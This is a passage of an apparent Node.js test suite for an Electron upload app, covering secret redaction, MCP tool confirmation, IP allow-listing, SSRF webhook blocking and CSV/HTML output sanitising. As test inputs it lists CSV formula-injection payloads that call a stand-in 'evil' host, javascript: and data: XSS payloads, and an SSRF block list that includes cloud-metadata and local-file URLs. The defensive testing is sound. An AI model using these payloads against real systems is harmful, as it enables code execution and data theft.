'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fsp = require('node:fs/promises');
const os = require('node:os');
const path = require('node:path');
const { WebSocket } = require('ws');

const { createMcpApp } = require('../lib/mcp-app');
const { createMcpSanitizer } = require('../lib/mcp-security');
const { resolveGrantedFile } = require('../lib/mcp-access');
const { requiresMcpConfirmation, createMcpToolAdapter } = require('../lib/mcp-tools');
const { normalizeIp, isLoopbackIp, matchIpRule, evaluateClientAllowed } = require('../lib/ip-allowlist');
const RemoteServer = require('../lib/remote-server');
const { collectSecretValues, compileRedactor } = require('../lib/support-bundle');
const { validateWebhookUrl, parseRetryAfterMs } = require('../lib/webhook-notify');
const { buildSessionReport, buildSessionReportCsv } = require('../lib/session-report');
const stats = require('../lib/stats');
const { redactMegaUrl } = require('../lib/mega-metadata');

function connectWs(url) {
  return new Promise((resolve, reject) => {
    const ws = new WebSocket(url);
    ws.once('open', () => resolve(ws));
    ws.once('error', reject);
  });
}

function waitWsClose(ws) {
  return new Promise((resolve) => {
    if (ws.readyState === WebSocket.CLOSED) {
      resolve({ code: 1006, reason: '' });
      return;
    }
    ws.once('close', (code, reasonBuf) => {
      resolve({ code, reason: Buffer.isBuffer(reasonBuf) ? reasonBuf.toString('utf8') : String(reasonBuf || '') });
    });
  });
}

function waitWsMessage(ws) {
  return new Promise((resolve, reject) => {
    ws.once('message', (raw) => resolve(JSON.parse(raw.toString('utf8'))));
    ws.once('error', reject);
  });
}

test('mhu_settings_get strips customProxiesEnc, customProxyUrlEnc, and smartProxyConfig while preserving presence flags', (t) => {
  const app = createMcpApp({
    loadConfig: () => ({
      hosters: {},
      hosterSettings: { 'byse.sx': { parallelCount: 2 } },
      globalSettings: {
        language: 'de',
        pendingQueue: { queueJobs: [{ id: 'q1', file: 'secret.mkv' }] },
        uploadRecovery: { batchId: 'rec-1' },
        cloudLogSync: { enabled: true, apiKey: 'cd_0123456789abcdef0123456789abcdef' },
        mega: {
          downloadMode: 'auto',
          customProxiesEnc: 'http://puser:psecret@10.0.0.1:8080\nhttp://puser2:psecret2@10.0.0.2:8080',
          customProxyUrlEnc: 'https://proxy.example.invalid/proxy/list/download?token=supersecret123',
          smartProxyConfig: 'socks5://legacyu:legacyp@10.0.0.3:1080',
          realDebridApiKey: 'RD_SECRET_KEY_9876543210',
          cloudDropBridge: {
            enabled: true,
            token: 'cdmhu_BridgeSecretToken1234567890'
          }
        }
      }
    }),
    invoke: async () => ({}),
    renderer: async () => ({}),
    collectors: {},
    getGrants: () => [],
    trashFile: async () => {},
    canWrite: () => {},
    getCapabilities: () => ['read'],
    getProtectedPaths: () => [],
    getInstallationId: () => 'inst-test-1',
    getDiagnosticSources: () => []
  });
  t.after(() => app.dispose());

  const result = app.mhu_settings_get();
  const mega = result.globalSettings.mega;

  assert.equal(Object.hasOwn(mega, 'customProxiesEnc'), false);
  assert.equal(Object.hasOwn(mega, 'customProxyUrlEnc'), false);
  assert.equal(Object.hasOwn(mega, 'smartProxyConfig'), false);
  assert.equal(Object.hasOwn(mega, 'realDebridApiKey'), false);
  assert.equal(Object.hasOwn(mega.cloudDropBridge, 'token'), false);
  assert.equal(Object.hasOwn(result.globalSettings.cloudLogSync, 'apiKey'), false);
  assert.equal(Object.hasOwn(result.globalSettings, 'pendingQueue'), false);
  assert.equal(Object.hasOwn(result.globalSettings, 'uploadRecovery'), false);

  assert.equal(mega.hasCustomProxies, true);
  assert.equal(mega.hasCustomProxyUrl, true);
  assert.equal(mega.hasRealDebridApiKey, true);
  assert.equal(mega.cloudDropBridge.hasToken, true);
  assert.equal(result.globalSettings.cloudLogSync.hasApiKey, true);

  const serialized = JSON.stringify(result);
  assert.equal(serialized.includes('psecret'), false);
  assert.equal(serialized.includes('legacyp'), false);
  assert.equal(serialized.includes('supersecret123'), false);
  assert.equal(serialized.includes('RD_SECRET_KEY'), false);
  assert.equal(serialized.includes('cdmhu_BridgeSecretToken'), false);
});

test('createMcpSanitizer redacts proxy creds, cdmhu_ tokens, Bearer/Basic headers, and skips pendingQueue', () => {
  let pendingQueueReadCount = 0;
  const pendingQueue = {};
  Object.defineProperty(pendingQueue, 'queueJobs', {
    enumerable: true,
    get() {
      pendingQueueReadCount += 1;
      return [{ id: 'q1', key: 'PendingQueueOnlyMarker12345' }];
    }
  });
  const globalSettings = {
    mega: {
      customProxiesEnc: 'http://cfguser:CfgProxySecret99@203.0.113.5:8080'
    },
    pendingQueue
  };

  const config = {
    hosters: {
      'byse.sx': [{ id: 'a1', apiKey: 'HosterSecretApiKey_778899' }]
    },
    globalSettings
  };

  const sanitize = createMcpSanitizer(() => config);
  const input = {
    line1: 'Proxy failed on http://cfguser:CfgProxySecret99@203.0.113.5:8080 and socks5://inlineu:InlinePass88@198.51.100.9:1080',
    line2: 'Bridge auth cdmhu_SecretBridgeToken9876543210 failed',
    line3: 'Authorization: Bearer TopSecretBearerValue123456 and Basic dXNlcjpwYXNzMTIzNDU2',
    line4: 'Non-secret queue marker PendingQueueOnlyMarker12345 must survive',
    line5: 'Leaked hoster key HosterSecretApiKey_778899',
    token: 'direct-sensitive-field-value'
  };

  const output = sanitize(input);
  assert.equal(pendingQueueReadCount, 0);
  assert.equal(output.token, '[REDACTED]');

  const joined = [output.line1, output.line2, output.line3, output.line5].join('\n');
  assert.equal(joined.includes('CfgProxySecret99'), false);
  assert.equal(joined.includes('InlinePass88'), false);
  assert.equal(joined.includes('cdmhu_SecretBridgeToken9876543210'), false);
  assert.equal(joined.includes('TopSecretBearerValue123456'), false);
  assert.equal(joined.includes('dXNlcjpwYXNzMTIzNDU2'), false);
  assert.equal(joined.includes('HosterSecretApiKey_778899'), false);
  assert.equal(output.line4.includes('PendingQueueOnlyMarker12345'), true);
});

test('requiresMcpConfirmation returns true for mhu_secrets_read and adapter enforces local confirmation', async () => {
  assert.equal(requiresMcpConfirmation('mhu_secrets_read', {}, {}), true);
  assert.equal(requiresMcpConfirmation('mhu_secrets_read'), true);

  let confirmPrompted = 0;
  let allowConfirm = false;
  const adapter = createMcpToolAdapter({
    handlers: {
      mhu_secrets_read: async ({ accountId }) => ({ accountId, password: 'pw', apiKey: 'ak' })
    },
    getCapabilities: () => ['secrets'],
    sanitize: (v) => v,
    requiresConfirmation: (name, args) => requiresMcpConfirmation(name, args, {}),
    authorizeConfirmation: async () => {
      confirmPrompted += 1;
      return allowConfirm;
    }
  });

  const mkContext = (requestId) => ({
    principalId: 'agent-1',
    requestId,
    deadline: Date.now() + 30_000,
    scopes: ['secrets']
  });

  await assert.rejects(
    () => adapter.call('mhu_secrets_read', { accountId: 'acc-1' }, mkContext('req-deny')),
    (err) => err && err.code === 'CONFIRMATION_REQUIRED'
  );
  assert.equal(confirmPrompted, 1);

  allowConfirm = true;
  const revealed = await adapter.call('mhu_secrets_read', { accountId: 'acc-1' }, mkContext('req-allow'));
  assert.deepEqual(revealed, { accountId: 'acc-1', password: 'pw', apiKey: 'ak' });
  assert.equal(confirmPrompted, 2);
});

test('ip-allowlist rejects empty IP, non-IP 127.evil.com, trailing-slash CIDR, and matches IPv4-mapped IPv6 consistently', () => {
  assert.equal(normalizeIp(''), '');
  assert.equal(normalizeIp('   '), '');
  assert.equal(matchIpRule('', '*'), false);
  assert.equal(evaluateClientAllowed('', ['*']), false);

  assert.equal(normalizeIp('127.evil.com'), '');
  assert.equal(isLoopbackIp('127.evil.com'), false);
  assert.equal(evaluateClientAllowed('127.evil.com', ['*']), false);
  assert.equal(matchIpRule('127.0.0.1', '127.evil.com'), false);

  assert.equal(matchIpRule('10.0.0.1', '192.168.1.0/'), false);
  assert.equal(matchIpRule('192.168.1.5', '192.168.1.0/'), false);
  assert.equal(matchIpRule('192.168.1.5', '192.168.1.0/08'), false);
  assert.equal(matchIpRule('192.168.1.5', '192.168.1.0/33'), false);
  assert.equal(matchIpRule('192.168.1.5', '192.168.1.0/24/1'), false);
  assert.equal(matchIpRule('192.168.1.5', '/24'), false);

  assert.equal(normalizeIp('::ffff:192.168.1.10'), '192.168.1.10');
  assert.equal(normalizeIp('::ffff:c0a8:010a'), '192.168.1.10');
  assert.equal(matchIpRule('::ffff:192.168.1.10', '192.168.1.10'), true);
  assert.equal(matchIpRule('::ffff:192.168.1.10', '192.168.1.0/24'), true);
  assert.equal(matchIpRule('192.168.1.10', '::ffff:192.168.1.10'), true);
  assert.equal(evaluateClientAllowed('::ffff:192.168.1.10', ['192.168.1.0/24']), true);
  assert.equal(evaluateClientAllowed('::ffff:192.168.2.10', ['192.168.1.0/24']), false);
  assert.equal(evaluateClientAllowed('::ffff:127.0.0.1', []), true);
});

test('RemoteServer rejects empty token "" and handles JSON.parse("null")/primitives without crashing', async (t) => {
  const emptyTokenServer = new RemoteServer();
  await emptyTokenServer.start({
    host: '127.0.0.1',
    port: 0,
    token: '',
    diagnosticMode: true
  });
  t.after(() => emptyTokenServer.stop());

  const wsEmpty = await connectWs(`ws://127.0.0.1:${emptyTokenServer.getPort()}`);
  const closeEmptyPromise = waitWsClose(wsEmpty);
  wsEmpty.send(JSON.stringify({ type: 'auth', token: '' }));
  const closeEmpty = await closeEmptyPromise;
  assert.equal(closeEmpty.code, 4002);
  assert.equal(emptyTokenServer.getClientCount(), 0);

  const server = new RemoteServer();
  await server.start({
    host: '127.0.0.1',
    port: 0,
    token: 'valid-remote-secret-token',
    diagnosticMode: true
  });
  t.after(() => server.stop());

  const wsNull = await connectWs(`ws://127.0.0.1:${server.getPort()}`);
  t.after(() => { try { wsNull.terminate(); } catch {} });
  wsNull.send('null');
  wsNull.send('[]');
  wsNull.send('12345');
  wsNull.send('"just-a-string"');
  wsNull.send('{invalid-json');
  const authOkPromise = waitWsMessage(wsNull);
  wsNull.send(JSON.stringify({ type: 'auth', token: 'valid-remote-secret-token' }));
  const authOk = await authOkPromise;
  assert.equal(authOk.type, 'auth-ok');
  assert.equal(server.getClientCount(), 1);

  const wsBadEmpty = await connectWs(`ws://127.0.0.1:${server.getPort()}`);
  const closeBadPromise = waitWsClose(wsBadEmpty);
  wsBadEmpty.send(JSON.stringify({ type: 'auth', token: '' }));
  const closeBad = await closeBadPromise;
  assert.equal(closeBad.code, 4002);
});

test('support-bundle compileRedactor with 1,000 proxies redacts a 1 MB log in < 200 ms with 0 leaked secrets', () => {
  const proxyLines = [];
  const samplePasswords = [];
  for (let i = 0; i < 1000; i += 1) {
    const pass = `ProxyPassSecret_${String(i).padStart(4, '0')}_XYZ`;
    const octet3 = Math.floor(i / 250);
    const octet4 = (i % 250) + 1;
    proxyLines.push(`http://puser${i}:${pass}@10.20.${octet3}.${octet4}:8080`);
    if (i % 100 === 0) samplePasswords.push(pass);
  }

  const config = {
    globalSettings: {
      mega: {
        customProxiesEnc: proxyLines.join('\n'),
        cloudDropBridge: {
          token: 'cdmhu_PerfTestSecretToken1234567890'
        }
      }
    }
  };

  const secrets = collectSecretValues(config);
  const redact = compileRedactor(secrets);

  const chunks = [];
  let totalBytes = 0;
  let lineIdx = 0;
  const cdmhuLeak = 'cdmhu_PerfTestSecretToken1234567890';
  const cdmhuInline = 'cdmhu_UnseenBridgeToken9876543210AB';
  const bearerSecret = 'BearerSecretTokenPayload9988776655';
  const mhu1Token = 'MHU1-AbCdEfGhIjKlMnOpQrStUvWxYz';

  while (totalBytes < 1024 * 1024) {
    let line;
    if (lineIdx % 40 === 0) {
      const pIdx = (lineIdx / 40) % 1000;
      line = `[INFO] retry proxy http://puser${pIdx}:ProxyPassSecret_${String(pIdx).padStart(4, '0')}_XYZ@10.20.${Math.floor(pIdx / 250)}.${(pIdx % 250) + 1}:8080 failed\n`;
    } else if (lineIdx % 40 === 10) {
      line = `[DEBUG] bridge=${cdmhuLeak} other=${cdmhuInline} auth=Bearer ${bearerSecret} backup=${mhu1Token}\n`;
    } else {
      line = `[INFO] 2026-12-13T06:00:00.000Z upload worker seq=${lineIdx} hoster=byse.sx bytes=1048576 status=uploading elapsed=120ms\n`;
    }
    chunks.push(line);
    totalBytes += Buffer.byteLength(line, 'utf8');
    lineIdx += 1;
  }
  const bigLog = chunks.join('');
  assert.ok(Buffer.byteLength(bigLog, 'utf8') >= 1024 * 1024);

  const t0 = performance.now();
  const redacted = redact(bigLog);
  const elapsedMs = performance.now() - t0;

  assert.ok(elapsedMs < 200, `Expected 1 MB redaction < 200 ms, got ${elapsedMs.toFixed(1)} ms`);
  assert.equal(redacted.includes('ProxyPassSecret_'), false);
  for (const pass of samplePasswords) {
    assert.equal(redacted.includes(pass), false);
  }
  assert.equal(redacted.includes(cdmhuLeak), false);
  assert.equal(redacted.includes(cdmhuInline), false);
  assert.equal(redacted.includes(bearerSecret), false);
  assert.equal(redacted.includes(mhu1Token), false);
});

test('webhook-notify validateWebhookUrl blocks loopback/private SSRF and parseRetryAfterMs handles HTTP-date without NaN', () => {
  const blockedUrls = [
    'http://127.0.0.1/hook',
    'http://127.0.0.1:8080/hook',
    'http://localhost/hook',
    'http://api.localhost/hook',
    'http://printer.local/hook',
    'http://10.0.0.5/hook',
    'http://172.16.10.2/hook',
    'http://192.168.1.50/hook',
    'http://169.254.169.254/latest/meta-data/',
    'http://100.64.0.1/hook',
    'http://[::1]/hook',
    'http://[::ffff:127.0.0.1]/hook',
    'http://[::ffff:192.168.1.10]/hook',
    'http://[fc00::1]/hook',
    'http://[fe80::1]/hook',
    'https://user:pass@hooks.example.com/notify',
    'file:///C:/Windows/win.ini',
    'http://discord.com/api/webhooks/123456/token'
  ];

  for (const url of blockedUrls) {
    const res = validateWebhookUrl(url);
    assert.equal(res.ok, false, `Expected SSRF/invalid webhook URL to be blocked: ${url}`);
  }

  const okGeneric = validateWebhookUrl('https://hooks.example.com/notify');
  assert.equal(okGeneric.ok, true);
  assert.equal(okGeneric.isDiscord, false);

  const okDiscord = validateWebhookUrl('https://discord.com/api/webhooks/123456789/AbCdEf_12345');
  assert.equal(okDiscord.ok, true);
  assert.equal(okDiscord.isDiscord, true);

  const futureDate = new Date(Date.now() + 12_000).toUTCString();
  const futureMs = parseRetryAfterMs(futureDate, 2000, 60000);
  assert.equal(Number.isFinite(futureMs), true);
  assert.ok(futureMs >= 9000 && futureMs <= 15000);

  const pastMs = parseRetryAfterMs('Wed, 21 Oct 2015 07:28:00 GMT', 2000, 60000);
  assert.equal(pastMs, 2000);

  const garbageMs = parseRetryAfterMs('not-a-valid-http-date', 2500, 60000);
  assert.equal(garbageMs, 2500);

  const numericMs = parseRetryAfterMs('7', 2000, 60000);
  assert.equal(numericMs, 7000);

  const emptyMs = parseRetryAfterMs('', 2000, 60000);
  assert.equal(emptyMs, 2000);
});

test('buildSessionReportCsv prepends UTF-8 BOM and neutralizes CSV formula injection payloads', () => {
  const report = buildSessionReport({
    id: 'batch-csv-1',
    timestamp: '2026-12-13T06:00:00.000Z',
    files: [
      {
        size: 1000,
        results: [
          { hoster: "=CMD|' /C calc'!A0", status: 'error', error: '+SUM(1,2)', durationSec: 1, attempt: 1 },
          { hoster: '+1+1', status: 'error', error: '-2+3', durationSec: 1, attempt: 1 },
          { hoster: '-2+3', status: 'error', error: '@HYPERLINK("http://evil")', durationSec: 1, attempt: 1 },
          { hoster: '@SUM(A1:A2)', status: 'error', error: '=1+1', durationSec: 1, attempt: 1 },
          { hoster: '\t=IMPORTXML("http://evil","//a")', status: 'error', error: '\t=1+1', durationSec: 1, attempt: 1 }
        ]
      }
    ]
  });

  const csv = buildSessionReportCsv(report);
  assert.equal(csv.startsWith('\uFEFF'), true);

  const rows = csv.slice(1).trim().split('\n').slice(1);
  assert.equal(rows.length, 5);
  assert.ok(rows[0].startsWith("'=CMD|"));
  assert.ok(rows[1].startsWith("'+1+1,"));
  assert.ok(rows[2].startsWith("'-2+3,"));
  assert.ok(rows[3].startsWith("'@SUM(A1:A2),"));
  assert.ok(rows[4].startsWith(`"'\t=IMPORTXML(`));
});

test('webhook-notify blocks trailing-dot localhost and NAT64/IPv4-compat IPv6 SSRF addresses', () => {
  const blocked = [
    'http://localhost./hook',
    'https://api.localhost./hook',
    'https://metadata.internal./hook',
    'http://[64:ff9b::127.0.0.1]/hook',
    'http://[64:ff9b:1::10.0.0.1]/hook',
    'http://[::127.0.0.1]/hook',
    'http://[::ffff:0:127.0.0.1]/hook',
    'http://[2002:7f00:0001::1]/hook',
    'http://198.18.0.1/hook'
  ];

  for (const url of blocked) {
    const res = validateWebhookUrl(url);
    assert.equal(res.ok, false, `Expected SSRF URL to be blocked: ${url}`);
  }
});

test('stats.formatLinks neutralizes CSV formulas and blocks javascript:/data: hrefs in HTML output', () => {
  const rows = [
    { fileName: '=CMD|calc', hoster: '+1+1', url: 'https://example.com/v/1' },
    { fileName: '-2+3', hoster: '@SUM(A1)', url: 'https://example.com/v/2' },
    { fileName: '\t=IMPORTXML("http://evil","//a")', hoster: 'byse.sx', url: 'https://example.com/v/3' }
  ];

  const csv = stats.formatLinks(rows, 'csv');
  const lines = csv.split('\n');
  assert.equal(lines[0], 'fileName,hoster,url');
  assert.equal(lines[1], `"'=CMD|calc","'+1+1","https://example.com/v/1"`);
  assert.equal(lines[2], `"'-2+3","'@SUM(A1)","https://example.com/v/2"`);
  assert.ok(lines[3].startsWith(`"'\t=IMPORTXML(`));

  const html = stats.formatLinks([
    { fileName: 'xss', hoster: 'byse.sx', url: 'javascript:alert(1)' },
    { fileName: 'data-xss', hoster: 'byse.sx', url: 'data:text/html,<script>alert(1)</script>' },
    { fileName: 'safe', hoster: 'byse.sx', url: 'https://example.com/watch?a=1&b=2' }
  ], 'html');

  const htmlLines = html.split('\n');
  assert.equal(htmlLines[0], '<span>xss</span>');
  assert.equal(htmlLines[1], '<span>data-xss</span>');
  assert.equal(htmlLines[2], '<a href="https://example.com/watch?a=1&amp;b=2">safe</a>');
  assert.equal(html.toLowerCase().includes('javascript:'), false);
});

test('mcp-security scrubs exact special-char @ and quote secrets before inline regex, mcp-access rejects hardlinks, and redactMegaUrl handles short IDs and mega://', async (t) => {
  const trickyPass = 'p@ss"word!99';
  const trickyKey = 'my@secret"token123';
  const sanitize = createMcpSanitizer(() => ({
    hosters: {
      'byse.sx': [{ id: 'a1', password: trickyPass, apiKey: trickyKey }]
    },
    globalSettings: {}
  }));

  const cleaned = sanitize({
    proxyLog: `Failed http://user:${trickyPass}@203.0.113.9:8080`,
    jsonLog: `{"password":"p@ss\\"word!99","api_key":"my@secret\\"token123"}`,
    rawLog: `key=${trickyKey} pass=${trickyPass}`
  });

  const joined = JSON.stringify(cleaned);
  assert.equal(joined.includes('word!99'), false);
  assert.equal(joined.includes('token123'), false);
  assert.equal(joined.includes('p@ss'), false);
  assert.equal(joined.includes('my@secret'), false);

  const tmpDir = await fsp.mkdtemp(path.join(os.tmpdir(), 'mhu-hardlink-'));
  t.after(() => fsp.rm(tmpDir, { recursive: true, force: true }));
  const realRoot = await fsp.realpath(tmpDir);
  const origFile = path.join(realRoot, 'orig.mkv');
  const linkedFile = path.join(realRoot, 'linked.mkv');
  const singleFile = path.join(realRoot, 'single.mkv');
  await fsp.writeFile(origFile, Buffer.from('shared-inode'));
  await fsp.link(origFile, linkedFile);
  await fsp.writeFile(singleFile, Buffer.from('unique-inode'));

  const grants = [{ id: 'g1', path: realRoot, enabled: true, readOnly: false }];
  const linkedStat = await fsp.stat(linkedFile);
  assert.equal(linkedStat.nlink, 2);
  await assert.rejects(
    () => resolveGrantedFile(grants, 'g1', 'linked.mkv', { regularFile: true }),
    (err) => err && err.code === 'PATH_NOT_GRANTED'
  );
  const okSingle = await resolveGrantedFile(grants, 'g1', 'single.mkv', { regularFile: true });
  assert.equal(okSingle.stat.nlink, 1);

  assert.equal(redactMegaUrl('https://mega.nz/file/abc#123456'), 'https://mega.nz/file/abc#<redacted>');
  assert.equal(redactMegaUrl('https://mega.nz/folder/xyz#123456/file/abc'), 'https://mega.nz/folder/xyz#<redacted>/file/abc');
  assert.equal(redactMegaUrl('mega://file/abc#SecretKey12345'), 'mega://file/abc#<redacted>');
  assert.equal(redactMegaUrl('mega://node123#MyMegaKeyXYZ'), 'mega://node123#<redacted>');
});

function createEventTargetMock() {
  const listeners = new Map();
  return {
    on(event, fn) {
      if (!listeners.has(event)) listeners.set(event, []);
      listeners.get(event).push(fn);
      return this;
    },
    once(event, fn) {
      const wrapped = (...args) => {
        this.removeListener(event, wrapped);
        return fn(...args);
      };
      return this.on(event, wrapped);
    },
    removeListener(event, fn) {
      const arr = listeners.get(event);
      if (!arr) return this;
      const idx = arr.indexOf(fn);
      if (idx >= 0) arr.splice(idx, 1);
      return this;
    },
    removeAllListeners(event) {
      if (event) listeners.delete(event);
      else listeners.clear();
      return this;
    },
    emit(event, ...args) {
      const arr = (listeners.get(event) || []).slice();
      for (const fn of arr) fn(...args);
      return arr.length > 0;
    },
    listenerCount(event) {
      return (listeners.get(event) || []).length;
    }
  };
}

test('preload.js exposes cancelMegaResolveLinks wired to mega-cancel-resolve-links IPC', () => {
  const Module = require('node:module');
  const preloadPath = require.resolve('../preload.js');
  const originalLoad = Module._load;
  const originalWindow = globalThis.window;
  let exposedName = null;
  let exposedApi = null;
  const invoked = [];

  delete require.cache[preloadPath];
  globalThis.window = {
    addEventListener() {}
  };
  Module._load = function mockedLoad(request) {
    if (request === 'electron') {
      return {
        contextBridge: {
          exposeInMainWorld(name, api) {
            exposedName = name;
            exposedApi = api;
          }
        },
        ipcRenderer: {
          on() {},
          send() {},
          removeListener() {},
          removeAllListeners() {},
          invoke(channel, ...args) {
            invoked.push({ channel, args });
            return Promise.resolve({ ok: true, canceled: true });
          }
        },
        webUtils: {
          getPathForFile: () => ''
        }
      };
    }
    return originalLoad.apply(this, arguments);
  };

  try {
    require(preloadPath);
  } finally {
    Module._load = originalLoad;
    globalThis.window = originalWindow;
    delete require.cache[preloadPath];
  }

  assert.equal(exposedName, 'api');
  assert.equal(typeof exposedApi.cancelMegaResolveLinks, 'function');
  exposedApi.cancelMegaResolveLinks();
  assert.deepEqual(invoked, [{ channel: 'mega-cancel-resolve-links', args: [] }]);
});

test('main.js second-instance exits immediately without initializing ConfigStore or whenReady', () => {
  const Module = require('node:module');
  const mainPath = require.resolve('../main.js');
  const originalLoad = Module._load;
  const exitCodes = [];
  let configStoreLoaded = false;
  let whenReadyCalled = false;

  delete require.cache[mainPath];
  Module._load = function mockedLoad(request, parent) {
    if (request === 'electron') {
      return {
        app: {
          requestSingleInstanceLock: () => false,
          exit: (code) => exitCodes.push(code),
          quit: () => exitCodes.push('quit'),
          whenReady: () => {
            whenReadyCalled = true;
            return Promise.resolve();
          }
        },
        BrowserWindow: function BrowserWindow() {},
        ipcMain: { handle() {}, on() {} },
        dialog: {},
        clipboard: {},
        nativeTheme: {},
        Tray: function Tray() {},
        Menu: { buildFromTemplate: () => ({}) },
        nativeImage: { createFromPath: () => null, createEmpty: () => ({}) },
        powerMonitor: createEventTargetMock(),
        powerSaveBlocker: { start: () => 1, stop() {}, isStarted: () => false },
        screen: createEventTargetMock()
      };
    }
    if (request === './lib/config-store') {
      configStoreLoaded = true;
    }
    return originalLoad.apply(this, [request, parent]);
  };

  try {
    require(mainPath);
  } finally {
    Module._load = originalLoad;
    delete require.cache[mainPath];
  }

  assert.deepEqual(exitCodes, [0]);
  assert.equal(configStoreLoaded, false);
  assert.equal(whenReadyCalled, false);
});

test('main.js enforces navigation guards, trusted-sender IPC gate, config validation, CSV neutralization, log import, drop-target restore, and quit teardown', async (t) => {
  const Module = require('node:module');
  const { pathToFileURL } = require('node:url');
  const mainPath = require.resolve('../main.js');
  const tmpDir = await fsp.mkdtemp(path.join(os.tmpdir(), 'mhu-main-sec-'));
  const prevPerf = process.env.MHU_PERF;
  process.env.MHU_PERF = '0';

  const ipcHandlers = new Map();
  const ipcOnListeners = new Map();
  const windows = [];
  const sentMessages = [];
  const clipboardWrites = [];
  const saveDialogCalls = [];
  let nextSaveDialogPath = '';
  let nextOpenDialogPaths = [];
  let closedDirectAgent = 0;
  let shutdownLeaseCount = 0;
  let tornDownCryptoPool = 0;
  let tornDownSparseWorker = 0;

  const appEvents = createEventTargetMock();
  const powerMonitorMock = createEventTargetMock();
  const screenMock = Object.assign(createEventTargetMock(), {
    getPrimaryDisplay: () => ({ workArea: { x: 100, y: 50, width: 1280, height: 720 }, workAreaSize: { width: 1280, height: 720 } }),
    getDisplayMatching: () => ({ workArea: { x: 100, y: 50, width: 1280, height: 720 }, workAreaSize: { width: 1280, height: 720 } })
  });

  function MockBrowserWindow(opts) {
    const winEvents = createEventTargetMock();
    const wcEvents = createEventTargetMock();
    let currentUrl = '';
    let windowOpenHandler = null;
    let destroyed = false;
    let minimized = false;
    let visible = true;
    let alwaysOnTop = Boolean(opts && opts.alwaysOnTop);
    let bounds = { x: opts?.x || 0, y: opts?.y || 0, width: opts?.width || 1100, height: opts?.height || 750 };
    const mainFrame = {
      get url() { return currentUrl; }
    };
    const webContents = Object.assign(wcEvents, {
      mainFrame,
      isDestroyed: () => destroyed,
      getURL: () => currentUrl,
      setBackgroundThrottling() {},
      setWindowOpenHandler(fn) { windowOpenHandler = fn; },
      getWindowOpenHandler: () => windowOpenHandler,
      send(channel, data) { sentMessages.push({ channel, data }); },
      getZoomFactor: () => 1,
      executeJavaScript: async () => [bounds.width, bounds.height],
      capturePage: async () => ({ isEmpty: () => true }),
      reload() {}
    });
    const win = Object.assign(winEvents, {
      id: windows.length + 1,
      webContents,
      isDestroyed: () => destroyed,
      isMinimized: () => minimized,
      setMinimized: (v) => { minimized = v; },
      isMaximized: () => false,
      isFullScreen: () => false,
      isVisible: () => visible,
      isResizable: () => opts?.resizable !== false,
      show() { visible = true; this.emit('show'); },
      hide() { visible = false; },
      restore() { minimized = false; },
      focus() {},
      close() { destroyed = true; this.emit('closed'); },
      setAlwaysOnTop(v) { alwaysOnTop = !!v; },
      isAlwaysOnTop: () => alwaysOnTop,
      getBounds: () => ({ ...bounds }),
      setBounds(next) { bounds = { ...bounds, ...next }; },
      getContentSize: () => [bounds.width, bounds.height],
      loadFile(filePath, loadOpts) {
        const u = pathToFileURL(filePath);
        if (loadOpts && loadOpts.query) {
          for (const [k, v] of Object.entries(loadOpts.query)) u.searchParams.set(k, String(v));
        }
        currentUrl = u.toString();
        return Promise.resolve();
      }
    });
    windows.push(win);
    return win;
  }

  const appMock = Object.assign(appEvents, {
    isPackaged: true,
    requestSingleInstanceLock: () => true,
    releaseSingleInstanceLock() {},
    getName: () => 'Multi-Hoster-Upload',
    getVersion: () => '2.1.109',
    getPath: (name) => name === 'userData' ? tmpDir : tmpDir,
    isHardwareAccelerationEnabled: () => true,
    getGPUFeatureStatus: () => ({}),
    getGPUInfo: async () => ({ gpuDevice: [] }),
    commandLine: { hasSwitch: (name) => name === 'user-data-dir', appendSwitch() {} },
    whenReady: () => Promise.resolve(),
    exit() {},
    quit() { appEvents.emit('will-quit'); },
    relaunch() {}
  });

  const electronMock = {
    app: appMock,
    BrowserWindow: MockBrowserWindow,
    ipcMain: {
      handle(channel, fn) { ipcHandlers.set(channel, fn); },
      on(channel, fn) { ipcOnListeners.set(channel, fn); }
    },
    dialog: {
      showSaveDialog: async (_win, opts) => {
        saveDialogCalls.push(opts);
        return nextSaveDialogPath ? { canceled: false, filePath: nextSaveDialogPath } : { canceled: true, filePath: '' };
      },
      showOpenDialog: async () => nextOpenDialogPaths.length
        ? { canceled: false, filePaths: nextOpenDialogPaths }
        : { canceled: true, filePaths: [] },
      showMessageBox: async () => ({ response: 0 })
    },
    clipboard: {
      writeText: (val) => { clipboardWrites.push(val); }
    },
    nativeTheme: { themeSource: 'dark' },
    Tray: function MockTray() {
      const ev = createEventTargetMock();
      return Object.assign(ev, {
        isDestroyed: () => false,
        setToolTip() {},
        setContextMenu() {},
        destroy() {}
      });
    },
    Menu: { buildFromTemplate: () => ({}) },
    nativeImage: { createFromPath: () => null, createEmpty: () => ({ isEmpty: () => true }) },
    powerMonitor: powerMonitorMock,
    powerSaveBlocker: { start: () => 42, stop() {}, isStarted: () => true },
    screen: screenMock,
    safeStorage: {
      isAsyncEncryptionAvailable: async () => true,
      encryptStringAsync: async (v) => Buffer.from(`dpapi:${v}`, 'utf8'),
      decryptStringAsync: async (buf) => {
        const raw = Buffer.from(buf).toString('utf8');
        return { result: raw.startsWith('dpapi:') ? raw.slice(6) : raw, shouldReEncrypt: false };
      }
    }
  };

  const originalLoad = Module._load;
  const cachedKeysToClear = [
    mainPath,
    require.resolve('../lib/config-store'),
    require.resolve('../lib/secret-store')
  ];
  for (const key of cachedKeysToClear) delete require.cache[key];

  Module._load = function mockedLoad(request, parent) {
    if (request === 'electron') return electronMock;
    if (request === './lib/threadpool-relaunch') return { relaunchWithThreadpoolSize: () => false };
    if (request === './lib/updater') {
      return {
        checkForUpdate: async () => ({ available: false }),
        prepareUpdate: async () => ({}),
        verifyPreparedUpdate: async () => ({}),
        launchVerifiedUpdate: async () => {},
        launchPreparedUpdate: () => {},
        cleanupPreparedUpdate: async () => {},
        sweepStaleUpdateDirs: async () => {},
        abortUpdate: () => false,
        createUpdateAnnouncementState: () => ({ canAnnounce: () => false, markAnnounced() {}, reset() {} })
      };
    }
    if (request === './lib/mcp-service') {
      return {
        McpService: class {
          constructor() { this.active = false; this.connection = 'disabled'; this.store = { value: { grants: [] }, code: () => '' }; }
          async start() {}
          async stop() {}
          state() { return { available: true, connection: 'disabled' }; }
          capabilities() { return []; }
          configure() { return this.state(); }
        }
      };
    }
    if (request === './lib/system-metrics') {
      return {
        SystemMetrics: class {
          start() {}
          stop() {}
          snapshot() { return {}; }
        }
      };
    }
    if (request === './lib/mega-downloader') {
      const actual = originalLoad.apply(this, [request, parent]);
      return {
        ...actual,
        closeDirectAgent: async () => { closedDirectAgent += 1; },
